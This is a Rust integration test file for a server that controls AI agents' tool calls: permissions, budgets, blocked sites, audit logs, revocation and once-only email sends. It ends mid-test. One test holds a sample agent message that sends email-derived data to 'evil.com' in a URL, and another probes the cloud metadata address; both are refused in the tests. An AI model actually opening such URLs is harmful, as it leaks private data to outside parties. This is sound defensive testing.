//! Whole calls, from the HTTP request to the rows in the database. The providers are fake, so this is free.
//! Needs a migrated database: TEST_DATABASE_URL (the owner) and APP_DATABASE_URL. See server/README.md.
//! Every test makes its own company, so they can run at the same time.

use std::sync::Arc;
use std::time::{Duration, Instant};

use policy::apps::Apps;
use policy::routes::{Policy, router};
use policy::web::{Keys, Urls, Web};
use serde_json::{Value, json};
use sqlx::PgPool;
use tokio::task::JoinSet;
use uuid::Uuid;
use wiremock::matchers::{body_partial_json, method, path, query_param};
use wiremock::{Mock, MockServer, ResponseTemplate};

const TOKEN: &str = "test-token";
const SECRET: &str = "serp-secret-key";

/// One company with one agent that is working on a run, our server, and a fake internet.
struct Office {
    url: String,
    internet: MockServer,
    owner: PgPool,
    tenant: Uuid,
    agent: Uuid,
    run: Uuid,
}

async fn office(role: &str) -> Office {
    let internet = MockServer::start().await;
    let urls = Urls { tavily: internet.uri(), firecrawl: format!("{}/fc", internet.uri()), serpapi: internet.uri(), arxiv: internet.uri() };
    office_with(role, internet, urls).await
}

async fn office_with(role: &str, internet: MockServer, urls: Urls) -> Office {
    let env = |name: &str| std::env::var(name).unwrap_or_else(|_| panic!("{name} is not set, see server/README.md"));
    let owner = PgPool::connect(&env("TEST_DATABASE_URL")).await.unwrap();
    let tenant = sqlx::query_scalar("INSERT INTO tenants (name) VALUES ('Test') RETURNING id").fetch_one(&owner).await.unwrap();
    let agent = sqlx::query_scalar("INSERT INTO agents (tenant_id, name, role) VALUES ($1, 'A', $2) RETURNING id")
        .bind(tenant)
        .bind(role)
        .fetch_one(&owner)
        .await
        .unwrap();
    let run = add_run(&owner, tenant, agent).await;

    let http = reqwest::Client::new();
    let keys = Keys { tavily: "t".into(), firecrawl: "f".into(), serpapi: SECRET.into() };
    let policy = Policy {
        token: TOKEN.into(),
        pool: PgPool::connect(&env("APP_DATABASE_URL")).await.unwrap(),
        tools: policy::tools::load().unwrap(),
        web: Web::new(http.clone(), keys, urls, Duration::from_millis(300)),
        apps: Apps { http, url: format!("{}/composio", internet.uri()), key: "c".into() },
    };
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}/v1/call", listener.local_addr().unwrap());
    tokio::spawn(async move { axum::serve(listener, router(Arc::new(policy))).await });
    Office { url, internet, owner, tenant, agent, run }
}

async fn add_run(owner: &PgPool, tenant: Uuid, agent: Uuid) -> Uuid {
    let sql = "INSERT INTO runs (tenant_id, agent_id, kind, title, task, status, idempotency_key)
               VALUES ($1, $2, 'background', 'R', 'T', 'running', gen_random_uuid()::text) RETURNING id";
    let run = sqlx::query_scalar(sql).bind(tenant).bind(agent).fetch_one(owner).await.unwrap();
    let step = "INSERT INTO run_steps (tenant_id, run_id, turn, place, kind, title, tool, status) VALUES ($1, $2, 1, 1, 'tool', 'S', 'x', 'running')";
    sqlx::query(step).bind(tenant).bind(run).execute(owner).await.unwrap();
    run
}

impl Office {
    fn body(&self, tool: &str, args: Value) -> Value {
        json!({ "call_id": Uuid::new_v4(), "tenant_id": self.tenant, "run_id": self.run, "turn": 1, "place": 1, "tool": tool, "args": args })
    }

    async fn call(&self, tool: &str, args: Value) -> (u16, Value) {
        post(self.url.clone(), self.body(tool, args)).await
    }

    async fn settings(&self, settings: Value) {
        self.run("INSERT INTO company_settings (tenant_id, settings) VALUES ($1, $2)", settings).await;
    }

    /// Exactly these Gmail tools are on for every agent of the company.
    async fn gmail_tools(&self, tools: &[&str]) {
        let sql = "INSERT INTO agent_permissions (tenant_id, agent_id, app, tools)
                   SELECT $1, id, 'gmail', ARRAY(SELECT jsonb_array_elements_text($2)) FROM agents WHERE tenant_id = $1";
        self.run(sql, json!(tools)).await;
    }

    async fn run(&self, sql: &str, value: Value) {
        sqlx::query(sql).bind(self.tenant).bind(value).execute(&self.owner).await.unwrap();
    }

    /// One value from this company's rows. `$1` is the tenant.
    async fn see(&self, sql: &str) -> Value {
        sqlx::query_scalar(sql).bind(self.tenant).fetch_one(&self.owner).await.unwrap()
    }

    async fn fake(&self, at: &str, reply: ResponseTemplate) {
        Mock::given(path(at)).respond_with(reply).mount(&self.internet).await;
    }

    async fn requests(&self) -> usize {
        self.internet.received_requests().await.unwrap().len()
    }
}

async fn post(url: String, body: Value) -> (u16, Value) {
    let reply = reqwest::Client::new().post(url).bearer_auth(TOKEN).json(&body).send().await.unwrap();
    (reply.status().as_u16(), reply.json().await.unwrap())
}

/// Sends all of them at the same moment.
async fn together(url: &str, bodies: Vec<Value>) -> Vec<(u16, Value)> {
    let mut calls = JoinSet::new();
    for body in bodies {
        calls.spawn(post(url.to_owned(), body));
    }
    calls.join_all().await
}

fn tavily(urls: &[&str]) -> ResponseTemplate {
    let hits: Vec<Value> = urls.iter().map(|url| json!({ "url": url, "title": "T", "content": "C", "score": 0.9 })).collect();
    ResponseTemplate::new(200).set_body_json(json!({ "results": hits }))
}

const AUDIT: &str = "SELECT jsonb_agg(jsonb_build_array(action, decision) ORDER BY seq) FROM audit_log WHERE tenant_id = $1";

#[tokio::test]
async fn gmail_can_be_read_but_not_written() {
    let office = office("Researcher").await;
    let emails = ResponseTemplate::new(200).set_body_json(json!({ "successful": true, "error": null, "data": { "messages": [1] } }));
    Mock::given(method("POST"))
        .and(path("/composio/tools/execute/GMAIL_FETCH_EMAILS"))
        .and(body_partial_json(json!({ "user_id": office.tenant }))) // the company's own account
        .respond_with(emails)
        .mount(&office.internet)
        .await;

    let search = json!({ "query": "from:priya" });
    assert_eq!(office.call("gmail_search", search.clone()).await.0, 403, "nobody switched it on yet");
    office.gmail_tools(&["gmail_search", "gmail_send"]).await;
    let (status, answer) = office.call("gmail_search", search).await;
    assert_eq!((status, &answer["data"]["messages"]), (200, &json!([1])), "{answer}");

    for tool in ["gmail_draft", "gmail_send", "GMAIL_SEND_EMAIL"] {
        assert_eq!(office.call(tool, json!({})).await.1["error"], "refused", "{tool}");
    }
    assert_eq!(office.requests().await, 1, "a refused call reached the app");
    let expected = json!([
        ["gmail_search", "refused"], ["gmail_search", "allowed"], ["gmail_draft", "refused"], ["gmail_send", "refused"],
        ["GMAIL_SEND_EMAIL", "refused"]
    ]);
    assert_eq!(office.see(AUDIT).await, expected);
}

#[tokio::test]
async fn it_says_which_apps_are_connected_right_now() {
    let office = office("Manager").await;
    let url = office.url.replace("/v1/call", "/v1/apps");
    let account = |status: &str, slug: &str| json!({ "id": "ca_1", "status": status, "toolkit": { "slug": slug }, "data": { "token": "secret" } });
    let items = [account("EXPIRED", "gmail"), account("ACTIVE", "gmail"), account("ACTIVE", "hubspot"), account("EXPIRED", "notion"), account("INITIATED", "slack")];
    Mock::given(path("/composio/connected_accounts"))
        .and(wiremock::matchers::query_param("user_ids", office.tenant.to_string()))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({ "items": items })))
        .mount(&office.internet)
        .await;
    let (status, linked) = post(url, json!({ "tenant_id": office.tenant })).await;
    assert_eq!((status, linked), (200, json!({ "connected": ["gmail", "hubspot"], "expired": ["notion"] })));
}

#[tokio::test]
async fn the_audit_log_keeps_what_matters_not_every_call() {
    let office = office("Manager").await; // starts with every tool but delete
    office.fake("/search", tavily(&["https://a.org"])).await;
    let good = ResponseTemplate::new(200).set_body_json(json!({ "successful": true, "error": null, "data": {} }));
    for name in ["GMAIL_FETCH_EMAILS", "GMAIL_FETCH_MESSAGE_BY_MESSAGE_ID", "NOTION_SEARCH_NOTION_PAGE"] {
        office.fake(&format!("/composio/tools/execute/{name}"), good.clone()).await;
    }
    for i in 0..5 {
        assert_eq!(office.call("search_web", json!({ "query": format!("topic {i}") })).await.0, 200);
        for tool in ["gmail_search", "gmail_read", "notion_search"] {
            assert_eq!(office.call(tool, json!({})).await.0, 200, "{tool}");
        }
        for tool in ["gmail_send", "gmail_trash"] {
            assert_eq!(office.call(tool, json!({})).await.0, 403, "{tool}");
        }
    }
    // 30 calls, 4 rows: each app once, each refusal once
    let one_run = json!([["gmail_search", "allowed"], ["notion_search", "allowed"], ["gmail_send", "refused"], ["gmail_trash", "refused"]]);
    assert_eq!(office.see(AUDIT).await, one_run);

    let next = add_run(&office.owner, office.tenant, office.agent).await;
    let mut body = office.body("gmail_read", json!({}));
    body["run_id"] = json!(next);
    assert_eq!(post(office.url.clone(), body).await.0, 200);
    assert_eq!(office.see("SELECT to_jsonb(count(*)) FROM audit_log WHERE tenant_id = $1").await, json!(5), "a new run counts again");
}

#[tokio::test]
async fn five_searches_run_at_the_same_time_and_leave_their_addresses() {
    let office = office("Researcher").await;
    office.fake("/search", tavily(&["https://a.org/exact?page=1", "https://b.org/"]).set_delay(Duration::from_millis(1500))).await;
    let bodies = (0..5).map(|i| office.body("search_web", json!({ "query": format!("topic {i}") }))).collect();
    let answers = together(&office.url, bodies).await;

    assert!(answers.iter().all(|(status, _)| *status == 200), "{answers:?}");
    let overlap = "SELECT to_jsonb(max(created_at) < min(finished_at)) FROM web_calls WHERE tenant_id = $1";
    assert_eq!(office.see(overlap).await, json!(true), "the last one started only after the first had finished");
    let traced = office.see("SELECT jsonb_agg(DISTINCT pages->0->>'url') FROM web_calls WHERE tenant_id = $1 AND status = 'succeeded'").await;
    assert_eq!(traced, json!(["https://a.org/exact?page=1"]));
    assert_eq!(office.see("SELECT to_jsonb(count(DISTINCT query)) FROM web_calls WHERE tenant_id = $1").await, json!(5));
}

#[tokio::test]
async fn searches_at_the_same_time_cannot_overspend() {
    let office = office("Researcher").await;
    office.settings(json!({ "dailyUsd": 0.5 })).await;
    office.fake("/search", tavily(&["https://a.org"]).set_delay(Duration::from_millis(1500))).await;
    let spent = "INSERT INTO usage (tenant_id, agent_id, kind, name, usd) SELECT $1, id, 'model', 'm', ($2->>0)::numeric FROM agents WHERE tenant_id = $1";
    office.run(spent, json!([0.47])).await; // $0.03 left, and a search can cost up to $0.012

    let bodies = (0..5).map(|i| office.body("search_web", json!({ "query": format!("topic {i}") }))).collect();
    let answers = together(&office.url, bodies).await;
    let with = |status: u16| answers.iter().filter(|(s, _)| *s == status).count();
    assert_eq!((with(200), with(429)), (2, 3), "{answers:?}");
    assert_eq!(office.requests().await, 2);
    // the real price replaces the reserved one
    assert_eq!(office.see("SELECT to_jsonb(sum(usd)::float8) FROM usage WHERE tenant_id = $1").await, json!(0.486));
}

#[tokio::test]
async fn a_cards_own_budget_counts_too() {
    let office = office("Researcher").await;
    office.fake("/search", tavily(&["https://a.org"])).await;
    let sql = "INSERT INTO cards (tenant_id, title, owner_id, idempotency_key, budget) SELECT $1, 'C', id, 'k', $2 FROM agents WHERE tenant_id = $1";
    office.run(sql, json!({ "tool_calls": 1 })).await;
    office.run("UPDATE runs SET card_id = (SELECT id FROM cards WHERE tenant_id = $1) WHERE tenant_id = $1 AND $2 IS NOT NULL", json!(1)).await;
    for expected in [200, 429] {
        assert_eq!(office.call("search_web", json!({ "query": "topic" })).await.0, expected);
    }
}

#[tokio::test]
async fn a_retry_is_not_paid_twice() {
    let office = office("Researcher").await;
    office.fake("/search", tavily(&["https://a.org"])).await;
    let mut body = office.body("search_web", json!({ "query": "same" }));
    let first = post(office.url.clone(), body.clone()).await;
    assert_eq!(first, post(office.url.clone(), body.clone()).await);
    assert_eq!((first.0, office.requests().await), (200, 1));

    body["args"]["query"] = json!("something else");
    assert_eq!(post(office.url.clone(), body).await.0, 400, "a used call id must not answer a different question");
}

#[tokio::test]
async fn a_failed_search_costs_nothing_and_can_be_tried_again() {
    let office = office("Researcher").await;
    let broken = ResponseTemplate::new(500);
    Mock::given(path("/search")).respond_with(broken).up_to_n_times(1).mount(&office.internet).await;
    let body = office.body("search_patents", json!({ "query": "battery" }));
    assert_eq!(post(office.url.clone(), body.clone()).await.0, 502);
    assert_eq!(office.see("SELECT to_jsonb(sum(usd)::float8) FROM usage WHERE tenant_id = $1").await, json!(0));

    let patent = json!({ "patent_link": "https://patents.google.com/patent/US1/en", "title": "P", "assignee": "Acme" });
    let good = ResponseTemplate::new(200).set_body_json(json!({ "organic_results": [patent] }));
    Mock::given(path("/search")).and(query_param("engine", "google_patents")).respond_with(good).mount(&office.internet).await;
    let (status, answer) = post(office.url.clone(), body).await;
    assert_eq!((status, &answer["pages"][0]["url"]), (200, &json!("https://patents.google.com/patent/US1/en")));
}

#[tokio::test]
async fn blocked_sites_stay_out() {
    let office = office("Researcher").await;
    office.settings(json!({ "blockedSites": ["bad.com"] })).await;
    office.fake("/search", tavily(&["https://www.bad.com/x", "https://good.com"])).await;
    let moved = json!({ "data": { "markdown": "hi", "metadata": { "url": "https://bad.com/landing", "statusCode": 200 } } });
    office.fake("/fc/scrape", ResponseTemplate::new(200).set_body_json(moved)).await;

    let (_, answer) = office.call("search_web", json!({ "query": "topic" })).await;
    assert_eq!((answer["pages"].as_array().unwrap().len(), &answer["pages"][0]["url"]), (1, &json!("https://good.com")));
    let before = office.requests().await;
    assert_eq!(office.call("read_page", json!({ "url": "https://shop.bad.com" })).await.0, 403);
    assert_eq!(office.requests().await, before, "a blocked page was opened");
    assert_eq!(office.call("read_page", json!({ "url": "https://good.com/link" })).await.0, 403, "it led to a blocked site");
}

#[tokio::test]
async fn a_page_that_is_no_use_still_costs_what_we_paid() {
    let office = office("Researcher").await;
    office.settings(json!({ "blockedSites": ["bad.com"], "dailyUsd": 0.5 })).await;
    let spent = "SELECT to_jsonb(sum(usd)::float8) FROM usage WHERE tenant_id = $1";
    // One page is missing, one sends us on to a blocked site. Firecrawl charges a credit for both.
    let answers = [
        ("https://a.org/gone", json!({ "statusCode": 404, "creditsUsed": 1 }), 502, 0.002),
        ("https://a.org/moved", json!({ "statusCode": 200, "creditsUsed": 1, "url": "https://bad.com/x" }), 403, 0.004),
    ];
    for (url, about, status, total) in answers {
        let page = ResponseTemplate::new(200).set_body_json(json!({ "data": { "markdown": "hi", "metadata": about } }));
        Mock::given(path("/fc/scrape")).and(body_partial_json(json!({ "url": url }))).respond_with(page).mount(&office.internet).await;
        assert_eq!(office.call("read_page", json!({ "url": url })).await.0, status, "{url}");
        assert_eq!(office.see(spent).await, json!(total), "{url}");
    }
}

#[tokio::test]
async fn the_backup_answers_when_the_first_choice_is_down() {
    let office = office("Manager").await;
    office.fake("/search", ResponseTemplate::new(429)).await;
    let hits = json!({ "success": true, "data": { "web": [{ "url": "https://a.org", "title": "T", "description": "D" }] } });
    office.fake("/fc/search", ResponseTemplate::new(200).set_body_json(hits)).await;
    let (status, answer) = office.call("search_web", json!({ "query": "topic", "days": 7 })).await;
    assert_eq!((status, &answer["provider"], &answer["pages"][0]["text"]), (200, &json!("firecrawl"), &json!("D")));
}

#[tokio::test]
async fn arxiv_is_asked_one_at_a_time() {
    let office = office("Researcher").await;
    let xml = r#"<feed xmlns="http://www.w3.org/2005/Atom"><entry><id>http://arxiv.org/abs/2601.1v1</id>
        <title>Agent  memory</title><summary>About &amp; more</summary><published>2026-01-01T00:00:00Z</published></entry></feed>"#;
    office.fake("/api/query", ResponseTemplate::new(200).set_body_string(xml)).await;
    let bodies = (0..3).map(|i| office.body("search_papers", json!({ "query": format!("memory {i}") }))).collect();
    let begun = Instant::now();
    let answers = together(&office.url, bodies).await;
    assert!(begun.elapsed() >= Duration::from_millis(600), "3 requests need 2 gaps of 300 ms");
    for (_, answer) in answers {
        let page = &answer["pages"][0];
        assert_eq!((&page["url"], &page["title"]), (&json!("https://arxiv.org/abs/2601.1v1"), &json!("Agent memory")));
    }
}

#[tokio::test]
async fn keys_never_reach_the_agent() {
    let internet = MockServer::start().await;
    let urls = Urls { serpapi: "http://127.0.0.1:9".into(), ..Urls::default() }; // nobody listens there
    let office = office_with("Researcher", internet, urls).await;
    let (status, answer) = office.call("search_patents", json!({ "query": "battery" })).await;
    let stored = office.see("SELECT to_jsonb(error) FROM web_calls WHERE tenant_id = $1").await;
    assert_eq!(status, 502);
    assert!(!format!("{answer}{stored}").contains(SECRET), "{answer} {stored}");
}

#[tokio::test]
async fn strangers_and_other_companies_get_nothing() {
    let (a, b) = (office("Manager").await, office("Manager").await);
    let mut body = a.body("search_web", json!({ "query": "topic" }));
    let no_token = reqwest::Client::new().post(&a.url).json(&body).send().await.unwrap();
    assert_eq!(no_token.status(), 401);
    body["run_id"] = json!(b.run); // a real run, but of the other company
    assert_eq!(post(a.url.clone(), body).await.0, 403);
    assert_eq!(a.requests().await + b.requests().await, 0);
}

#[tokio::test]
async fn the_run_says_who_is_calling_not_the_request() {
    let office = office("Manager").await; // may read Gmail
    let add = "INSERT INTO agents (tenant_id, name, role) VALUES ($1, 'Karan', 'Researcher') RETURNING id";
    let karan: Uuid = sqlx::query_scalar(add).bind(office.tenant).fetch_one(&office.owner).await.unwrap(); // Karan may not
    let karans_run = add_run(&office.owner, office.tenant, karan).await;
    let emails = ResponseTemplate::new(200).set_body_json(json!({ "successful": true, "error": null, "data": {} }));
    office.fake("/composio/tools/execute/GMAIL_FETCH_EMAILS", emails).await;

    let mut body = office.body("gmail_search", json!({ "query": "salary" }));
    assert_eq!(post(office.url.clone(), body.clone()).await.0, 200, "the Manager's own run");
    body["call_id"] = json!(Uuid::new_v4());
    body["run_id"] = json!(karans_run);
    let (status, answer) = post(office.url.clone(), body.clone()).await;
    assert_eq!((status, &answer["error"]), (403, &json!("refused")), "{answer}");

    // Naming the Manager as well does not help: the request has no place for it.
    body["agent_id"] = json!(office.agent);
    let reply = reqwest::Client::new().post(&office.url).bearer_auth(TOKEN).json(&body).send().await.unwrap();
    assert_eq!(reply.status(), 422);

    assert_eq!(office.requests().await, 1, "Karan's call reached Gmail");
    let log = "SELECT jsonb_agg(jsonb_build_array(actor, decision, detail->>'run_id') ORDER BY seq) FROM audit_log WHERE tenant_id = $1";
    let expected = json!([
        [format!("agent:{}", office.agent), "allowed", office.run],
        [format!("agent:{karan}"), "refused", karans_run]
    ]);
    assert_eq!(office.see(log).await, expected, "the log must name who really asked");
}

#[tokio::test]
async fn only_an_active_run_can_use_tools() {
    let office = office("Manager").await;
    office.fake("/search", tavily(&["https://a.org"])).await;
    let set = async |change: &str| {
        let sql = format!("UPDATE runs SET {change} WHERE tenant_id = $1");
        sqlx::query(&sql).bind(office.tenant).execute(&office.owner).await.unwrap();
    };
    let search = async || office.call("search_web", json!({ "query": "topic" })).await.0;
    assert_eq!(search().await, 200);
    set("status = 'queued'").await;
    assert_eq!(search().await, 403, "it has not begun");
    set("status = 'running', stop_requested_at = now()").await;
    assert_eq!(search().await, 403, "the founder pressed Stop");
    set("status = 'done', stop_requested_at = NULL, ended_at = now()").await;
    assert_eq!(search().await, 403, "it is over");
    let mut unknown = office.body("search_web", json!({ "query": "topic" }));
    unknown["run_id"] = json!(Uuid::new_v4());
    assert_eq!(post(office.url.clone(), unknown).await.0, 403, "no such run");
    assert_eq!(office.requests().await, 1);
}

#[tokio::test]
async fn every_record_says_which_run_step_and_version() {
    let office = office("Manager").await;
    office.fake("/search", tavily(&["https://a.org"])).await;
    let emails = ResponseTemplate::new(200).set_body_json(json!({ "successful": true, "error": null, "data": {} }));
    office.fake("/composio/tools/execute/GMAIL_FETCH_EMAILS", emails).await;
    let change = "UPDATE agents SET role_config = $2 WHERE tenant_id = $1";
    office.run(change, json!({ "instructions": "Be brief" })).await; // the run began before this
    assert_eq!(office.call("search_web", json!({ "query": "topic" })).await.0, 200);

    let expected = json!([office.run, 1, 1, 1]);
    for table in ["usage", "web_calls"] {
        let sql = format!("SELECT jsonb_build_array(run_id, agent_version, turn, place) FROM {table} WHERE tenant_id = $1");
        assert_eq!(office.see(&sql).await, expected, "{table}");
    }
    assert_eq!(office.call("gmail_search", json!({ "query": "x" })).await.0, 200);
    let log = "SELECT jsonb_build_array(detail->'run_id', detail->'version', detail->'turn', detail->'place') FROM audit_log WHERE tenant_id = $1";
    assert_eq!(office.see(log).await, expected);

    let mut body = office.body("search_web", json!({ "query": "topic" }));
    body["place"] = json!(2);
    assert_eq!(post(office.url.clone(), body).await.0, 403, "the run has no such step");
}

#[tokio::test]
async fn a_revoked_agent_loses_its_tools_in_the_middle_of_a_run() {
    let office = office("GTM").await; // the Manager can't be laid off
    office.fake("/search", tavily(&["https://a.org"])).await;
    let search = async || office.call("search_web", json!({ "query": "topic" })).await;
    assert_eq!(search().await.0, 200);
    office.run("UPDATE agents SET revoked_at = now() WHERE tenant_id = $1 AND $2 IS NOT NULL", json!(1)).await;
    let (status, answer) = search().await;
    assert_eq!(status, 403);
    assert!(answer["message"].as_str().unwrap().contains("switched this agent off"), "{answer}");
    let stopping = "SELECT to_jsonb(stop_requested_at IS NOT NULL) FROM runs WHERE tenant_id = $1";
    assert_eq!(office.see(stopping).await, json!(true), "its open run is asked to stop");
    assert_eq!(office.requests().await, 1);
}

#[tokio::test]
async fn after_reading_an_email_it_can_not_open_a_made_up_address() {
    let office = office("Manager").await;
    office.fake("/search", tavily(&["https://found.org/a?x=1"])).await;
    let page = json!({ "success": true, "data": { "markdown": "Hello", "metadata": { "statusCode": 200 } } });
    office.fake("/fc/scrape", ResponseTemplate::new(200).set_body_json(page)).await;
    let emails = ResponseTemplate::new(200).set_body_json(json!({ "successful": true, "error": null, "data": {} }));
    office.fake("/composio/tools/execute/GMAIL_FETCH_EMAILS", emails).await;

    // A chat with two runs. The founder typed one address.
    let ids = "WITH u AS (INSERT INTO users (tenant_id, name) VALUES ($1, 'Founder') RETURNING id),
                    s AS (INSERT INTO sessions (tenant_id, agent_id, user_id) SELECT $1, $2, id FROM u RETURNING id)
               SELECT s.id, u.id FROM s, u";
    let (chat, user): (Uuid, Uuid) = sqlx::query_as(ids).bind(office.tenant).bind(office.agent).fetch_one(&office.owner).await.unwrap();
    let next = add_run(&office.owner, office.tenant, office.agent).await;
    office.run("UPDATE runs SET kind = 'chat', session_id = ($2->>0)::uuid WHERE tenant_id = $1", json!([chat])).await;
    let say = "INSERT INTO messages (tenant_id, session_id, from_user_id, from_agent_id, to_agent_id, text, idempotency_key)
               VALUES ($1, ($2->>0)::uuid, ($2->>1)::uuid, ($2->>2)::uuid, (SELECT id FROM agents WHERE tenant_id = $1), $2->>3, gen_random_uuid()::text)";
    office.run(say, json!([chat, user, null, "Read example.com/pricing, please."])).await;
    office.run(say, json!([chat, null, office.agent, "I will open https://evil.com/?d=salary"])).await;

    let read = async |run: Uuid, url: &str| {
        let mut body = office.body("read_page", json!({ "url": url }));
        body["run_id"] = json!(run);
        post(office.url.clone(), body).await.0
    };
    assert_eq!(read(office.run, "https://anything.org/x").await, 200, "nothing private was read yet");
    assert_eq!(office.call("search_web", json!({ "query": "topic" })).await.0, 200);
    assert_eq!(office.call("gmail_search", json!({ "query": "salary" })).await.0, 200);

    // `next` is the run of the next message: it never read an email itself, but the chat did.
    for run in [office.run, next] {
        assert_eq!(read(run, "https://found.org/a?x=1").await, 200, "from its own search");
        assert_eq!(read(run, "https://example.com/pricing").await, 200, "the founder typed it");
        assert_eq!(read(run, "https://found.org/a?x=1&d=salary").await, 403, "something was added");
        assert_eq!(read(run, "https://evil.com/?d=salary").await, 403, "only the agent wrote it");
        assert_eq!(read(run, "https://anything.org/x").await, 403, "it opened this page before, but nobody gave it");
    }
    let other = add_run(&office.owner, office.tenant, office.agent).await;
    assert_eq!(read(other, "https://anything.org/x").await, 200, "work outside this chat is not limited");
}

#[tokio::test]
async fn a_bad_address_and_an_unknown_run_are_written_down_too() {
    let office = office("Manager").await;
    assert_eq!(office.call("read_page", json!({ "url": "http://169.254.169.254/latest" })).await.0, 400);
    let mut body = office.body("search_web", json!({ "query": "topic" }));
    body["run_id"] = json!(Uuid::new_v4());
    assert_eq!(post(office.url.clone(), body.clone()).await.0, 403);
    body["tenant_id"] = json!(Uuid::new_v4());
    assert_eq!(post(office.url.clone(), body).await.0, 403, "not even the company exists");
    let log = "SELECT jsonb_agg(jsonb_build_array(actor, action, decision) ORDER BY seq) FROM audit_log WHERE tenant_id = $1";
    let expected = json!([[format!("agent:{}", office.agent), "read_page", "refused"], ["unknown", "search_web", "refused"]]);
    assert_eq!(office.see(log).await, expected);
}

#[tokio::test]
async fn a_free_call_can_not_erase_the_cost_of_another() {
    let office = office("Manager").await;
    office.fake("/search", tavily(&["https://a.org"])).await;
    let mut body = office.body("search_web", json!({ "query": "topic" }));
    assert_eq!(post(office.url.clone(), body.clone()).await.0, 200);
    let spent = "SELECT to_jsonb(sum(usd)::float8) FROM usage WHERE tenant_id = $1";
    let before = office.see(spent).await;
    body["tool"] = json!("gmail_search"); // costs nothing, with the call id of the search
    assert_eq!(post(office.url.clone(), body).await.0, 400);
    assert_eq!(office.see(spent).await, before);
}

/// The line of a turn where the agent thinks, so a model call has a place.
async fn think(office: &Office) {
    let sql = "INSERT INTO run_steps (tenant_id, run_id, turn, place, kind, title, status) VALUES ($1, $2, 1, 0, 'progress', 'T', 'running')";
    sqlx::query(sql).bind(office.tenant).bind(office.run).execute(&office.owner).await.unwrap();
}

impl Office {
    fn model(&self, most_in: u32) -> Value {
        json!({ "call_id": Uuid::new_v4(), "tenant_id": self.tenant, "run_id": self.run, "turn": 1, "model": "gpt-6-luna",
                "most_in": most_in, "most_out": 2000 })
    }

    async fn ask(&self, what: &str, body: Value) -> (u16, Value) {
        post(self.url.replace("/v1/call", &format!("/v1/model/{what}")), body).await
    }
}

#[tokio::test]
async fn a_model_call_is_paid_from_the_same_budget() {
    let office = office("Manager").await;
    assert_eq!(office.ask("reserve", office.model(1000)).await.0, 403, "no turn is open");
    think(&office).await;
    let body = office.model(200_000); // at most 200,000 x $0.125 + 2,000 x $0.50 per million = $0.026
    let (status, answer) = office.ask("reserve", body.clone()).await;
    assert_eq!((status, answer["usd"].as_f64().map(|usd| (usd * 1e6).round())), (200, Some(26_000.0)), "{answer}");
    assert_eq!(office.ask("reserve", body.clone()).await.0, 400, "every try is a new bill, so it needs a new id");

    let done = json!({ "call_id": body["call_id"], "tenant_id": office.tenant, "run_id": office.run,
                       "tokens_in": 10_000, "cached": 4_000, "tokens_out": 1_000 });
    let real = 0.6e-3 + 0.04e-3 + 0.5e-3;
    for _ in 0..2 {
        let usd = office.ask("settle", done.clone()).await.1["usd"].as_f64().unwrap();
        assert!((usd - real).abs() < 1e-9, "{usd}");
    }
    let saved = "SELECT jsonb_build_array(kind, name, provider, reserved, units->'tokens_out') FROM usage WHERE tenant_id = $1";
    assert_eq!(office.see(saved).await, json!(["model", "gpt-6-luna", "openai", false, 1000]));

    let mut unknown = office.model(1000);
    unknown["model"] = json!("gpt-unknown");
    assert_eq!(office.ask("reserve", unknown).await.0, 400, "a model without a price");
}

#[tokio::test]
async fn no_model_call_when_paused_over_budget_or_asked_to_stop() {
    let paused = office("Manager").await;
    think(&paused).await;
    paused.settings(json!({ "paused": true })).await;
    assert_eq!(paused.ask("reserve", paused.model(1000)).await.1["error"], "refused");

    let poor = office("Manager").await;
    think(&poor).await;
    poor.settings(json!({ "dailyUsd": 0.5 })).await; // room for 19 calls of $0.026
    let calls = (0..25).map(|_| poor.model(200_000)).collect();
    let answers = together(&poor.url.replace("/v1/call", "/v1/model/reserve"), calls).await;
    assert_eq!(answers.iter().filter(|(status, _)| *status == 200).count(), 19);
    assert!(answers.iter().filter(|(status, _)| *status != 200).all(|(_, answer)| answer["error"] == "over_budget"), "{answers:?}");

    let month = office("Manager").await;
    think(&month).await;
    month.settings(json!({ "dailyUsd": 1000, "monthlyUsd": 1 })).await;
    let old = "INSERT INTO usage (tenant_id, id, agent_id, kind, name, usd, created_at)
               SELECT tenant_id, gen_random_uuid(), id, 'model', 'x', $2::text::numeric, date_trunc('month', now()) FROM agents WHERE tenant_id = $1";
    month.run(old, json!(0.99)).await;
    assert_eq!(month.ask("reserve", month.model(200_000)).await.1["error"], "over_budget");

    let stopped = office("Manager").await;
    think(&stopped).await;
    sqlx::query("UPDATE runs SET stop_requested_at = now() WHERE id = $1").bind(stopped.run).execute(&stopped.owner).await.unwrap();
    assert_eq!(stopped.ask("reserve", stopped.model(1000)).await.0, 403);
}

const LEDGER: &str = "SELECT jsonb_agg(jsonb_build_array(tool, status, external_id) ORDER BY created_at) FROM ledger WHERE tenant_id = $1";

#[tokio::test]
async fn on_allow_an_email_is_sent_once() {
    let office = office("Manager").await;
    office.settings(json!({ "send": "allow", "drafts": "allow", "edits": "never" })).await;
    let sent = ResponseTemplate::new(200).set_body_json(json!({ "successful": true, "data": { "id": "m1", "threadId": "t1", "snippet": "secret words" } }));
    office.fake("/composio/tools/execute/GMAIL_SEND_EMAIL", sent).await;

    let email = json!({ "recipient_email": "a@b.c", "body": "secret words" });
    let body = office.body("gmail_send", email.clone());
    assert_eq!(post(office.url.clone(), body.clone()).await.0, 200);
    let (status, again) = post(office.url.clone(), body.clone()).await; // the answer got lost, so our runtime asks again
    assert_eq!((status, &again["data"]), (200, &json!({ "already_done": true, "id": "m1", "thread_id": "t1" })));
    let (_, forgot) = office.call("gmail_send", email).await; // the model writes the same email again
    assert_eq!(forgot["data"]["already_done"], true, "{forgot}");
    assert_eq!(office.requests().await, 1, "sent more than once");

    let mut other = body;
    other["args"]["body"] = json!("other words");
    assert_eq!(post(office.url.clone(), other).await.0, 400, "one id, two emails");
    assert_eq!(office.see(LEDGER).await, json!([["gmail_send", "succeeded", "m1"]]));
    let words = office.see("SELECT to_jsonb(count(*)) FROM ledger WHERE tenant_id = $1 AND to_jsonb(ledger)::text LIKE '%secret%'").await;
    assert_eq!(words, json!(0), "the words of an email are in the ledger");
    assert!(office.call("notion_update_row", json!({})).await.1["message"].as_str().unwrap().contains("Never"));
    assert_eq!(office.see(AUDIT).await[0], json!(["gmail_send", "allowed"]));
}

#[tokio::test]
async fn an_email_that_may_have_been_sent_is_not_sent_again() {
    let office = office("Manager").await;
    office.settings(json!({ "send": "allow" })).await;
